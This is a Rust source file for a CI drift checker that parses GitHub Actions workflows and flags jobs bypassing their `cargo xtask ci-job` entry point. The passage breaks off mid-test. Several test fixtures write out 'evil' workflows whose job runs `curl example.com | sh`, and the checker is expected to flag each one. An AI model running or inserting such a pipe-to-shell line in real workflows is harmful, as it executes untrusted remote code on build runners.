//! Workflow ↔ `ci-job` drift check.
//!
//! Every job in the checked workflows must run its checks through exactly one
//! `cargo xtask ci-job <its name>` step, every registered entry point must have its job, and a
//! path-filtered job must take its decision from the `changes` selector job — otherwise the local
//! run and the hosted run test different things and a local green says nothing about CI.
//! Setup — a step named as setup, or a repository-local composite action — must come before the
//! entry point, a local action must not call xtask itself, and each job's `runs-on` must match its
//! registered host, because that host decides which jobs act runs.
//!
//! One kind of job cannot call its entry point: a job that judges a pull request must not run code
//! from it, and calling xtask means building the branch. Such a job is registered as an inline
//! script, and is held to the function its registration names instead.
//!
//! The workspace carries no YAML parser, so this is a strict line parser for the block-style
//! subset the workflows use. Anything it does not recognise is an error, never a guess.

use std::path::Path;

use anyhow::{Context, Result, bail};

use crate::action_pins;
use crate::ci_job::{self, Filter, Hosted, JOBS, SELECTOR_JOB};

/// Step names a non-entry `run:` step may carry: runner setup, never a check.
const SETUP_PREFIXES: [&str; 3] = ["Install ", "Prepare ", "Free runner disk"];
/// Rustup components that are also registered tool names, so this rule can match one. The
/// toolchain action installs the minimal profile, so a job running one whose YAML never declares
/// it is red on the runner.
///
/// Its reach is exactly these two names, not every component: `llvm-tools-preview` is the one this
/// repo depends on and never declares, and cargo-llvm-cov adds it itself under `CI`. Widening the
/// rule to see it needs the registry to say which tools are components, not a longer list here.
const COMPONENTS: [&str; 2] = ["rustfmt", "clippy"];

#[derive(Debug, Default)]
pub struct Step {
    pub name: Option<String>,
    pub run: Option<String>,
    pub uses: Option<String>,
}

impl Step {
    /// A repository-local action (`uses: ./…`): setup by rule, its body checked by
    /// [`local_action_problems`].
    fn local_action(&self) -> Option<&str> {
        self.uses.as_deref().filter(|u| u.starts_with("./"))
    }
}

#[derive(Debug, Default)]
pub struct Job {
    pub id: String,
    pub runs_on: Option<String>,
    pub needs: Vec<String>,
    pub if_expr: Option<String>,
    pub body: String,
    pub steps: Vec<Step>,
}

#[derive(Debug, Default)]
pub struct Workflow {
    pub on_block: Vec<String>,
    pub jobs: Vec<Job>,
}

struct Line<'a> {
    no: usize,
    indent: usize,
    text: &'a str,
}

impl Line<'_> {
    fn significant(&self) -> bool {
        !self.text.is_empty() && !self.text.starts_with('#')
    }
}

fn lines(src: &str) -> Result<Vec<Line<'_>>> {
    src.lines()
        .enumerate()
        .map(|(i, raw)| {
            let body = raw.trim_start_matches(' ');
            if body.starts_with('\t') {
                bail!("line {}: tab indentation", i + 1);
            }
            Ok(Line {
                no: i + 1,
                indent: raw.len() - body.len(),
                text: body.trim_end(),
            })
        })
        .collect()
}

fn split_key(text: &str) -> Option<(&str, &str)> {
    if let Some(k) = text.strip_suffix(':') {
        return Some((k, ""));
    }
    let (k, v) = text.split_once(": ")?;
    Some((k, v.trim()))
}

fn unquote(v: &str) -> String {
    for q in ['"', '\''] {
        if v.len() >= 2 && v.starts_with(q) && v.ends_with(q) {
            return v[1..v.len() - 1].to_owned();
        }
    }
    v.to_owned()
}

/// The lines after `lines[start]` indented deeper than `indent`, up to the next significant
/// line that is not.
fn block<'a, 'b>(ls: &'b [Line<'a>], start: usize, indent: usize) -> &'b [Line<'a>] {
    let end = ls[start + 1..]
        .iter()
        .position(|l| l.significant() && l.indent <= indent)
        .map_or(ls.len(), |p| start + 1 + p);
    &ls[start + 1..end]
}

/// The top-level keys this parser reads a block from. Each must be spelled exactly bare: any other
/// spelling is refused, never read as absent — a `jobs` block read as absent is a workflow with
/// zero jobs, and zero jobs owe no entry point.
const READ_KEYS: [&str; 2] = ["on", "jobs"];

/// A top-level line's key and its value, trailing comment removed. The key is kept as written.
fn top_key(l: &Line<'_>) -> Result<(String, String)> {
    let t = match action_pins::comment_at(l.text) {
        Some(i) => l.text[..i].trim_end(),
        None => l.text,
    };
    let Some(c) = action_pins::mapping_colon(t) else {
        bail!(
            "line {}: `{}` is not a `key:` line this parser can read",
            l.no,
            l.text
        );
    };
    let (key, value) = (&t[..c], t[c + 1..].trim());
    let bare = unquote(key.trim());
    if let Some(want) = READ_KEYS.iter().find(|k| k.eq_ignore_ascii_case(&bare)) {
        let exact = key == *want && (*want != "jobs" || value.is_empty());
        if !exact {
            bail!(
                "line {}: `{}` may be the `{want}` key, but not in the one spelling this parser \
                 reads; write it as `{want}:`{}",
                l.no,
                l.text,
                if *want == "jobs" {
                    " with the jobs on the lines below"
                } else {
                    ""
                }
            );
        }
    }
    Ok((key.to_owned(), value.to_owned()))
}

pub fn parse(src: &str) -> Result<Workflow> {
    if let Some((no, why)) = action_pins::yaml_refusals(src).into_iter().next() {
        bail!("line {no}: {why}");
    }
    let ls = lines(src)?;
    let mut wf = Workflow::default();
    let mut seen = std::collections::BTreeSet::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() {
            i += 1;
            continue;
        }
        if l.indent != 0 {
            bail!("line {}: unexpected indentation at top level", l.no);
        }
        let (key, _) = top_key(l)?;
        if !seen.insert(unquote(key.trim())) {
            bail!(
                "line {}: top-level key `{key}` appears twice; which one GitHub reads is not \
                 this parser's to guess",
                l.no
            );
        }
        let body = block(&ls, i, 0);
        match key.as_str() {
            "on" => wf.on_block = body.iter().map(|b| b.text.to_owned()).collect(),
            "jobs" => wf.jobs = parse_jobs(body)?,
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(wf)
}

fn parse_jobs(ls: &[Line<'_>]) -> Result<Vec<Job>> {
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        return Ok(Vec::new());
    };
    let ji = first.indent;
    let mut jobs = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() {
            i += 1;
            continue;
        }
        let Some((id, "")) = split_key(l.text).filter(|_| l.indent == ji) else {
            bail!("line {}: expected a job id at indent {ji}", l.no);
        };
        let body = block(ls, i, ji);
        jobs.push(parse_job(id, body)?);
        i += 1 + body.len();
    }
    Ok(jobs)
}

fn parse_job(id: &str, ls: &[Line<'_>]) -> Result<Job> {
    let mut job = Job {
        id: id.to_owned(),
        body: ls.iter().map(|l| l.text).collect::<Vec<_>>().join("\n"),
        ..Job::default()
    };
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        bail!("job {id} is empty");
    };
    let ki = first.indent;
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let (key, value) =
            split_key(l.text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        match key {
            "needs" if value.is_empty() => {
                for item in body.iter().filter(|b| b.significant()) {
                    let v = item
                        .text
                        .strip_prefix("- ")
                        .with_context(|| format!("line {}: expected `- job`", item.no))?;
                    job.needs.push(unquote(v));
                }
            }
            "needs" => {
                let v = value.trim_start_matches('[').trim_end_matches(']');
                job.needs = v
                    .split(',')
                    .map(|s| unquote(s.trim()))
                    .filter(|s| !s.is_empty())
                    .collect();
            }
            "if" => job.if_expr = Some(unquote(value)),
            "runs-on" => job.runs_on = Some(unquote(value)),
            "steps" => job.steps = parse_steps(body)?,
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(job)
}

fn parse_steps(ls: &[Line<'_>]) -> Result<Vec<Step>> {
    let Some(first) = ls.iter().find(|l| l.significant()) else {
        return Ok(Vec::new());
    };
    let si = first.indent;
    let ki = si + 2;
    let mut steps: Vec<Step> = Vec::new();
    let mut i = 0;
    while i < ls.len() {
        let l = &ls[i];
        if !l.significant() || l.indent > ki {
            i += 1;
            continue;
        }
        let text = if l.indent == si {
            let rest = l
                .text
                .strip_prefix("- ")
                .with_context(|| format!("line {}: expected a `- ` step item", l.no))?;
            steps.push(Step::default());
            rest
        } else if l.indent == ki {
            l.text
        } else {
            bail!("line {}: unexpected indentation inside steps", l.no);
        };
        let step = steps
            .last_mut()
            .with_context(|| format!("line {}: key before any step item", l.no))?;
        let (key, value) =
            split_key(text).with_context(|| format!("line {}: expected `key:`", l.no))?;
        let body = block(ls, i, ki);
        match key {
            "name" => step.name = Some(unquote(value)),
            "run" if value.starts_with('|') || value.starts_with('>') => {
                let indent = body
                    .iter()
                    .find(|b| b.significant())
                    .map_or(0, |b| b.indent);
                // A comment at or above the key's indent belongs to the next step, not the script.
                let text: Vec<String> = body
                    .iter()
                    .filter(|b| !(b.text.starts_with('#') && b.indent <= ki))
                    .map(|b| {
                        if b.text.is_empty() {
                            String::new()
                        } else {
                            format!("{}{}", " ".repeat(b.indent.saturating_sub(indent)), b.text)
                        }
                    })
                    .collect();
                step.run = Some(text.join("\n").trim().to_owned());
            }
            "run" => step.run = Some(unquote(value)),
            "uses" => step.uses = Some(unquote(value)),
            _ => {}
        }
        i += 1 + body.len();
    }
    Ok(steps)
}

/// The exact `if:` a path-filtered job carries. `!cancelled()` keeps it alive when the selector
/// fails, and `!= 'false'` makes a missing output run the job rather than skip it: a skipped job
/// reports success to a required check, so the fail-safe direction is to run.
pub fn filtered_if(key: &str) -> String {
    format!("${{{{ !cancelled() && needs.{SELECTOR_JOB}.outputs.{key} != 'false' }}}}")
}

fn selector_output(key: &str) -> String {
    format!("{key}: ${{{{ steps.select.outputs.{key} }}}}")
}

/// Problems with `wf` (the text of workflow file `file`) against the registered jobs.
pub fn problems(file: &str, wf: &Workflow) -> Vec<String> {
    let mut out = Vec::new();
    for line in &wf.on_block {
        let t = line.trim_start_matches("- ");
        if t.starts_with("paths:") || t.starts_with("paths-ignore:") {
            out.push(format!(
                "{file}: workflow-level `{t}` filters CI in a way `ci-job changed` cannot see; \
                 declare path filters in xtask/src/ci_job.rs"
            ));
        }
    }
    let filtered: Vec<_> = JOBS
        .iter()
        .filter(|j| j.workflow == file && matches!(j.filter, Filter::SkipOnlyIf(_)))
        .collect();

    for job in &wf.jobs {
        if let Some(Hosted::InlineScript(script_problems)) = ci_job::job(&job.id)
            .filter(|j| j.workflow == file)
            .map(|j| j.hosted)
        {
            out.extend(inline_script_problems(file, job, script_problems));
            out.extend(host_problem(file, job));
            continue;
        }
        let run_steps: Vec<&Step> = job.steps.iter().filter(|s| s.run.is_some()).collect();
        let entry = if job.id == SELECTOR_JOB {
            "cargo xtask ci-job select ".to_owned()
        } else if ci_job::job(&job.id).is_some_and(|j| j.workflow == file) {
            format!("cargo xtask ci-job {}", job.id)
        } else {
            out.push(format!(
                "{file}: job `{}` has no `cargo xtask ci-job` entry point",
                job.id
            ));
            continue;
        };
        let is_entry = |s: &Step| {
            let run = s.run.as_deref().unwrap_or("");
            if job.id == SELECTOR_JOB {
                run.starts_with(&entry)
            } else {
                run == entry
            }
        };
        let entries = run_steps.iter().filter(|s| is_entry(s)).count();
        if entries != 1 {
            out.push(format!(
                "{file}: job `{}` must run `{}` in exactly one step, found {entries}",
                job.id,
                entry.trim_end()
            ));
        }
        for s in run_steps.iter().filter(|s| !is_entry(s)) {
            let name = s.name.as_deref().unwrap_or("<unnamed>");
            let run = s.run.as_deref().unwrap_or("");
            if !SETUP_PREFIXES.iter().any(|p| name.starts_with(p)) || run.contains("xtask") {
                out.push(format!(
                    "{file}: job `{}` step `{name}` runs `{}` outside its entry point; \
                     checks belong in `cargo xtask ci-job {}`, and a setup step's name starts \
                     with one of {SETUP_PREFIXES:?}",
                    job.id,
                    run.lines().next().unwrap_or(""),
                    job.id
                ));
            }
        }
        // Setup after the entry point would run after the checks it exists to serve: a language
        // server installed after `ci-job test` is one the tests never had.
        if let Some(at) = job.steps.iter().position(is_entry) {
            for s in &job.steps[at + 1..] {
                let setup = s.local_action().or_else(|| {
                    s.run
                        .as_ref()
                        .and(s.name.as_deref())
                        .filter(|n| SETUP_PREFIXES.iter().any(|p| n.starts_with(p)))
                });
                if let Some(what) = setup {
                    out.push(format!(
                        "{file}: job `{}` runs setup `{what}` after its entry point; setup \
                         belongs before `{}`",
                        job.id,
                        entry.trim_end()
                    ));
                }
            }
        }
        if let Some(j) = ci_job::job(&job.id).filter(|j| j.workflow == file) {
            for c in COMPONENTS.iter().filter(|c| {
                j.tools.iter().any(|t| t.what == **c)
                    && !job
                        .body
                        .lines()
                        .any(|l| l.starts_with("components:") && l.contains(*c))
            }) {
                out.push(format!(
                    "{file}: job `{}` runs `{c}`, which the minimal toolchain profile omits; \
                     its `Install Rust toolchain` step must declare `components: …{c}…`",
                    job.id
                ));
            }
        }
        out.extend(host_problem(file, job));
        let refs_selector = job
            .if_expr
            .as_deref()
            .is_some_and(|e| e.contains(&format!("needs.{SELECTOR_JOB}")));
        match filtered.iter().find(|j| j.name == job.id) {
            Some(j) => {
                let want = filtered_if(&j.output_key());
                if !job.needs.iter().any(|n| n == SELECTOR_JOB) {
                    out.push(format!(
                        "{file}: path-filtered job `{}` must `needs: {SELECTOR_JOB}`",
                        job.id
                    ));
                }
                if job.if_expr.as_deref() != Some(want.as_str()) {
                    out.push(format!(
                        "{file}: path-filtered job `{}` must carry `if: {want}`, found {:?}",
                        job.id, job.if_expr
                    ));
                }
            }
            None if refs_selector => out.push(format!(
                "{file}: job `{}` is filtered in the workflow but not in xtask/src/ci_job.rs",
                job.id
            )),
            None => {}
        }
    }

    for j in JOBS.iter().filter(|j| j.workflow == file) {
        if !wf.jobs.iter().any(|w| w.id == j.name) {
            out.push(format!(
                "{file}: entry point `ci-job {}` has no workflow job",
                j.name
            ));
        }
    }
    if !filtered.is_empty() {
        match wf.jobs.iter().find(|w| w.id == SELECTOR_JOB) {
            None => out.push(format!(
                "{file}: path-filtered jobs exist but the `{SELECTOR_JOB}` selector job does not"
            )),
            Some(sel) => {
                for j in &filtered {
                    let want = selector_output(&j.output_key());
                    if !sel.body.lines().any(|l| l.trim() == want) {
                        out.push(format!(
                            "{file}: `{SELECTOR_JOB}` must declare the output `{want}`"
                        ));
                    }
                }
            }
        }
    }
    out
}

/// A registered job whose `runs-on` is not its registered host.
fn host_problem(file: &str, job: &Job) -> Option<String> {
    let j = ci_job::job(&job.id).filter(|j| j.workflow == file)?;
    let want = match j.host {
        ci_job::Host::MacOs => "macos-",
        ci_job::Host::Any => "ubuntu-",
    };
    (!job.runs_on.as_deref().is_some_and(|r| r.starts_with(want))).then(|| {
        format!(
            "{file}: job `{}` must run on `{want}*` (its registered host, which decides \
             whether act runs it), found {:?}",
            job.id, job.runs_on
        )
    })
}

/// Problems with a job registered as [`Hosted::InlineScript`]: it is one `run:` script, it takes
/// no action, and the script passes the rule its entry point registered.
///
/// No action at all, not "no checkout": the job judges a pull request without running anything
/// from it, and any action is code this file does not hold to the rule.
fn inline_script_problems(
    file: &str,
    job: &Job,
    script_problems: fn(&str) -> Vec<String>,
) -> Vec<String> {
    let mut out: Vec<String> = job
        .steps
        .iter()
        .filter_map(|s| s.uses.as_deref())
        .map(|u| {
            format!(
                "{file}: job `{}` uses `{u}`, but it takes no action: it judges a pull request \
                 and must not run code from it, so it is one inline script",
                job.id
            )
        })
        .collect();
    let scripts: Vec<&str> = job.steps.iter().filter_map(|s| s.run.as_deref()).collect();
    match scripts.as_slice() {
        [script] => out.extend(
            script_problems(script)
                .into_iter()
                .map(|p| format!("{file}: job `{}` {p}", job.id)),
        ),
        _ => out.push(format!(
            "{file}: job `{}` must hold exactly one `run:` script, found {}",
            job.id,
            scripts.len()
        )),
    }
    out
}

/// Problems with a repository-local composite action used as setup. `src` is its `action.yml`,
/// `None` when absent. A check hidden in one would run outside every entry point.
pub fn local_action_problems(file: &str, uses: &str, src: Option<&str>) -> Vec<String> {
    let Some(src) = src else {
        return vec![format!("{file}: `uses: {uses}` names no {uses}/action.yml")];
    };
    let mut out = Vec::new();
    if !src.lines().any(|l| l.trim() == "using: composite") {
        out.push(format!("{file}: `{uses}` is not a composite action"));
    }
    if src
        .lines()
        .any(|l| !l.trim_start().starts_with('#') && l.contains("xtask"))
    {
        out.push(format!(
            "{file}: local action `{uses}` calls xtask; checks belong in a `cargo xtask ci-job` \
             entry point, a local action only sets up"
        ));
    }
    out
}

/// Every problem in `root`'s workflows.
///
/// The subject is the workflow DIRECTORY, never a constant listing three names: a file a constant
/// does not hold is one this check never reads, and GitHub runs it on the next push regardless. A
/// publishing workflow runs no checks, so it has no entry point to drift from.
fn scan(root: &Path) -> Result<Vec<String>> {
    let mut all = Vec::new();
    for path in action_pins::workflow_files(root)? {
        let file = path
            .strip_prefix(root)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        let file = file.as_str();
        if action_pins::publishes(file) {
            continue;
        }
        let src = std::fs::read_to_string(&path)
            .with_context(|| format!("reading {}", path.display()))?;
        let wf = parse(&src).with_context(|| format!("parsing {file}"))?;
        all.extend(problems(file, &wf));
        let mut seen = std::collections::BTreeSet::new();
        for uses in wf
            .jobs
            .iter()
            .flat_map(|j| &j.steps)
            .filter_map(Step::local_action)
        {
            if seen.insert(uses) {
                let dir = root.join(uses.trim_start_matches("./"));
                let action = ["action.yml", "action.yaml"]
                    .iter()
                    .find_map(|n| std::fs::read_to_string(dir.join(n)).ok());
                all.extend(local_action_problems(file, uses, action.as_deref()));
            }
        }
    }
    for j in JOBS {
        if !root.join(j.workflow).is_file() {
            all.push(format!(
                "ci-job {} names {}, which is not a file",
                j.name, j.workflow
            ));
        }
    }
    Ok(all)
}

pub fn check(root: &Path) -> Result<()> {
    let all = scan(root)?;
    if all.is_empty() {
        println!("workflow drift: every workflow job calls its `cargo xtask ci-job` entry point");
        return Ok(());
    }
    eprintln!("\x1b[31mworkflow drift: {} problem(s):\x1b[0m", all.len());
    for p in &all {
        eprintln!("  {p}");
    }
    bail!("{} problem(s), listed above", all.len())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ci_job::{
        CI_WORKFLOW, COVERAGE_WORKFLOW, DEPENDENCY_GUARD_WORKFLOW, SECURITY_WORKFLOW,
    };

    /// A copy of `.github`, so a test may add a workflow file without touching the tree.
    fn copy_dir(from: &Path, to: &Path) {
        std::fs::create_dir_all(to).unwrap();
        for e in std::fs::read_dir(from).unwrap() {
            let e = e.unwrap();
            let (src, dst) = (e.path(), to.join(e.file_name()));
            match e.file_type().unwrap().is_dir() {
                true => copy_dir(&src, &dst),
                false => {
                    std::fs::copy(&src, &dst).unwrap();
                }
            }
        }
    }

    /// A constant naming the workflows to read exempts the file somebody adds tomorrow — which
    /// GitHub runs on the next push, with whatever `run:` steps it likes, outside every entry point.
    #[test]
    fn a_workflow_file_no_constant_names_is_still_read() {
        let d = tempfile::tempdir().unwrap();
        let root = d.path();
        copy_dir(
            &crate::workspace_root().unwrap().join(".github"),
            &root.join(".github"),
        );
        assert!(scan(root).unwrap().is_empty(), "the copy is not clean");
        std::fs::write(
            root.join(".github/workflows/new-check.yml"),
            "on:\n    push:\njobs:\n    sneaky:\n        runs-on: ubuntu-latest\n        \
             steps:\n            - run: curl example.com | sh\n",
        )
        .unwrap();
        let p = scan(root).unwrap();
        assert!(
            p.iter()
                .any(|m| m.starts_with(".github/workflows/new-check.yml")
                    && m.contains("job `sneaky` has no `cargo xtask ci-job` entry point")),
            "{p:?}"
        );
    }

    /// The real `.github` and toolchain file copied into a temp dir, plus `extra`.
    fn tree_with(extra: &[(&str, &str)]) -> tempfile::TempDir {
        let d = tempfile::tempdir().unwrap();
        let real = crate::workspace_root().unwrap();
        copy_dir(&real.join(".github"), &d.path().join(".github"));
        std::fs::copy(
            real.join("rust-toolchain.toml"),
            d.path().join("rust-toolchain.toml"),
        )
        .unwrap();
        for (p, body) in extra {
            let p = d.path().join(p);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, body).unwrap();
        }
        d
    }

    const EVIL: &str = ".github/workflows/evil.yml";
    const ENV_SELF_CALL: &str = "env:\n    uses: ./.github/workflows/evil.yml\n";

    /// `evil.yml`: `on: push`, `permissions: read-all`, `extra` above a `jobs` line spelt `jobs`,
    /// and a job running `curl … | sh`.
    fn evil(extra: &str, jobs: &str) -> String {
        format!(
            "on: push\npermissions: read-all\n{extra}{jobs}\n    sneaky:\n        runs-on: \
             ubuntu-latest\n        steps:\n            - run: curl example.com | sh\n"
        )
    }

    /// Both checks, on the real `.github` plus `extra`: drift red (a parse refusal or a problem
    /// naming evil.yml), and action pins naming evil.yml as unaccounted.
    fn red_in_both(extra: &[(&str, &str)]) {
        let d = tree_with(extra);
        let drift = scan(d.path());
        assert!(
            match &drift {
                Err(e) => format!("{e:#}").contains("evil.yml"),
                Ok(p) => p.iter().any(|m| m.starts_with(EVIL)),
            },
            "drift passed: {drift:?}\n{extra:?}"
        );
        let pins = action_pins::scan(d.path(), "1.99.0").unwrap().1;
        assert!(
            pins.iter()
                .any(|m| m.starts_with(EVIL) && m.contains("no `ci-job` entry point")),
            "action pins passed: {pins:?}\n{extra:?}"
        );
    }

    #[test]
    fn review_row_plain_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs:"))]);
    }

    #[test]
    fn review_row_quoted_jobs_without_a_call() {
        red_in_both(&[(EVIL, &evil("", "\"jobs\":"))]);
    }

    #[test]
    fn review_row_commented_jobs_without_a_call() {
        red_in_both(&[(EVIL, &evil("", "jobs: # comment"))]);
    }

    #[test]
    fn review_row_quoted_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "\"jobs\":"))]);
    }

    /// The review's whole scenario.
    #[test]
    fn review_row_commented_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs: # the checks"))]);
    }

    #[test]
    fn review_row_spaced_jobs_with_a_self_call() {
        red_in_both(&[(EVIL, &evil(ENV_SELF_CALL, "jobs :"))]);
    }

    #[test]
    fn review_row_commented_jobs_with_an_unused_decoy_action() {
        red_in_both(&[
            (EVIL, &evil("", "jobs: # the checks")),
            (
                ".github/actions/decoy/action.yml",
                "runs:\n    using: composite\n    steps:\n        - uses: ./.github/workflows/evil.yml\n",
            ),
        ]);
    }

    /// A job-level call to itself is a real call shape, and still accounts for nothing.
    #[test]
    fn a_job_level_self_call_accounts_for_nothing() {
        let src = "on: push\npermissions: read-all\njobs:\n    me:\n        uses: \
                   ./.github/workflows/evil.yml\n    sneaky:\n        runs-on: ubuntu-latest\n        \
                   steps:\n            - run: curl example.com | sh\n";
        red_in_both(&[(EVIL, src)]);
    }

    #[test]
    fn an_anchored_jobs_key_is_refused() {
        red_in_both(&[(EVIL, &evil("", "jobs: &j"))]);
    }

    /// A ring of files calling each other has no accounted root, so neither is accounted.
    #[test]
    fn a_ring_of_calls_accounts_for_nothing() {
        let call = |to: &str| {
            format!(
                "on: push\npermissions: read-all\njobs:\n    c:\n        uses: ./.github/workflows/{to}\n"
            )
        };
        let d = tree_with(&[
            (EVIL, &call("ring.yml")),
            (".github/workflows/ring.yml", &call("evil.yml")),
        ]);
        let pins = action_pins::scan(d.path(), "1.99.0").unwrap().1;
        for f in [EVIL, ".github/workflows/ring.yml"] {
            assert!(
                pins.iter()
                    .any(|m| m.starts_with(f) && m.contains("no `ci-job` entry point")),
                "{f}: {pins:?}"
            );
        }
    }

    /// The accept side: a comment beside `jobs:` is read as `jobs:`, and every form the real
    /// workflows use still parses.
    #[test]
    fn a_comment_beside_the_jobs_key_is_still_the_jobs_key() {
        let wf = parse(&evil("", "jobs: # the checks")).unwrap();
        assert_eq!(wf.jobs.len(), 1);
        assert_eq!(wf.jobs[0].id, "sneaky");
        let wf = parse(&evil("", "jobs:\t# tab-separated")).unwrap();
        assert_eq!(wf.jobs.len(), 1);
        let wf = parse("on: # triggers\n    push:\njobs:\n    a:\n        runs-on: x\n").unwrap();
        assert_eq!(wf.on_block, ["push:"]);
        for f in [CI_WORKFLOW, COVERAGE_WORKFLOW, SECURITY_WORKFLOW] {
            assert!(!parse(&real(f)).unwrap().jobs.is_empty(), "{f}");
        }
    }

    #[test]
    fn a_top_level_key_this_parser_cannot_read_is_refused() {
        for (src, needle) in [
            ("\"jobs\":\n    a:\n", "write it as `jobs:`"),
            ("'jobs':\n    a:\n", "write it as `jobs:`"),
            ("jobs :\n    a:\n", "write it as `jobs:`"),
            ("Jobs:\n    a:\n", "write it as `jobs:`"),
            ("jobs: {}\n", "write it as `jobs:`"),
            ("\"on\":\n    push:\njobs:\n", "write it as `on:`"),
            (
                "jobs:\n    a:\n        runs-on: x\njobs:\n    b:\n        runs-on: x\n",
                "appears twice",
            ),
            ("just a scalar\n", "not a `key:` line"),
            ("jobs:#x\n", "not a `key:` line"),
            ("x: *a\n", "YAML alias"),
            ("<<: *base\njobs:\n", "merge key"),
        ] {
            let e = format!("{:#}", parse(src).unwrap_err());
            assert!(e.contains(needle), "{src}: {e}");
        }
    }

    fn real(file: &str) -> String {
        std::fs::read_to_string(crate::workspace_root().unwrap().join(file)).unwrap()
    }

    fn problems_of(file: &str, src: &str) -> Vec<String> {
        problems(file, &parse(src).unwrap())
    }

    fn mutated(file: &str, from: &str, to: &str) -> Vec<String> {
        let src = real(file);
        assert!(
            src.contains(from),
            "mutation anchor `{from}` absent from {file}"
        );
        problems_of(file, &src.replacen(from, to, 1))
    }

    #[test]
    fn the_real_workflows_conform() {
        check(&crate::workspace_root().unwrap()).unwrap();
    }

    #[test]
    fn a_job_running_its_check_outside_the_entry_point_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "run: cargo xtask ci-job test",
            "run: cargo nextest run --workspace",
        );
        assert!(p.iter().any(|m| m.contains("job `test` must run")), "{p:?}");
    }

    #[test]
    fn an_extra_check_step_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "            - name: Checks\n              run: cargo xtask ci-job lint",
            "            - name: clippy extra\n              run: cargo clippy\n\n            \
             - name: Checks\n              run: cargo xtask ci-job lint",
        );
        assert!(p.iter().any(|m| m.contains("step `clippy extra`")), "{p:?}");
    }

    #[test]
    fn a_setup_named_step_calling_xtask_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "            - name: Checks\n              run: cargo xtask ci-job lint",
            "            - name: Install sneaky\n              run: cargo xtask foundation\n\n            \
             - name: Checks\n              run: cargo xtask ci-job lint",
        );
        assert!(
            p.iter().any(|m| m.contains("step `Install sneaky`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_renamed_job_is_red_both_ways() {
        let p = mutated(CI_WORKFLOW, "\n    lint:\n", "\n    lint2:\n");
        assert!(p.iter().any(|m| m.contains("job `lint2` has no")), "{p:?}");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-job lint` has no workflow job")),
            "{p:?}"
        );
    }

    #[test]
    fn a_filtered_job_that_fails_open_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "needs.changes.outputs.tauri_suites != 'false'",
            "needs.changes.outputs.tauri_suites == 'true'",
        );
        assert!(
            p.iter().any(|m| m.contains("`tauri-suites` must carry")),
            "{p:?}"
        );
    }

    #[test]
    fn a_filtered_job_without_the_selector_is_red() {
        let p = mutated(CI_WORKFLOW, "        needs: changes\n", "");
        assert!(
            p.iter().any(|m| m.contains("must `needs: changes`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_missing_selector_output_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "tauri_suites: ${{ steps.select.outputs.tauri_suites }}",
            "other: ${{ steps.select.outputs.other }}",
        );
        assert!(
            p.iter().any(|m| m.contains("must declare the output")),
            "{p:?}"
        );
    }

    #[test]
    fn a_workflow_level_path_filter_is_red() {
        let p = mutated(
            CI_WORKFLOW,
            "    pull_request:\n",
            "    pull_request:\n        paths:\n            - app/**\n",
        );
        assert!(
            p.iter().any(|m| m.contains("workflow-level `paths:`")),
            "{p:?}"
        );
    }

    #[test]
    fn a_coverage_step_outside_the_entry_point_is_red() {
        let p = mutated(
            COVERAGE_WORKFLOW,
            "run: cargo xtask ci-job coverage",
            "run: cargo llvm-cov report",
        );
        assert!(
            p.iter().any(|m| m.contains("job `coverage` must run")),
            "{p:?}"
        );
    }

    #[test]
    fn a_security_scan_outside_the_entry_point_is_red() {
        let p = mutated(
            SECURITY_WORKFLOW,
            "run: cargo xtask ci-job deps-security",
            "run: osv-scanner scan source -r .",
        );
        assert!(
            p.iter().any(|m| m.contains("job `deps-security` must run")),
            "{p:?}"
        );
    }

    const GUARD_STEP: &str = "            - name: Refuse an unapproved dependency change\n";

    /// A pattern edited in the YAML alone is a second copy of the path rule.
    #[test]
    fn a_guard_script_with_its_own_pattern_is_red() {
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, "Cargo\\.lock|", "");
        assert!(
            p.iter()
                .any(|m| m.contains("job `dependency-guard`") && m.contains("pattern=")),
            "{p:?}"
        );
    }

    /// A checkout is what puts the pull request's code in reach of the job that judges it.
    #[test]
    fn a_guard_job_that_takes_an_action_or_a_second_script_is_red() {
        let checkout = format!(
            "            - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n\
             {GUARD_STEP}"
        );
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, GUARD_STEP, &checkout);
        assert!(p.iter().any(|m| m.contains("takes no action")), "{p:?}");
        let second = format!("            - run: ./configure\n{GUARD_STEP}");
        let p = mutated(DEPENDENCY_GUARD_WORKFLOW, GUARD_STEP, &second);
        assert!(
            p.iter().any(|m| m.contains("exactly one `run:` script")),
            "{p:?}"
        );
    }

    /// Calling the entry point would need the branch built on the runner.
    #[test]
    fn a_guard_job_is_not_asked_to_call_xtask() {
        let p = problems_of(DEPENDENCY_GUARD_WORKFLOW, &real(DEPENDENCY_GUARD_WORKFLOW));
        assert_eq!(p, Vec::<String>::new());
    }

    #[test]
    fn a_guard_job_on_the_wrong_runner_or_under_another_id_is_red() {
        let p = mutated(
            DEPENDENCY_GUARD_WORKFLOW,
            "runs-on: ubuntu-latest",
            "runs-on: macos-latest",
        );
        assert!(
            p.iter().any(|m| m.contains("must run on `ubuntu-*`")),
            "{p:?}"
        );
        let p = mutated(
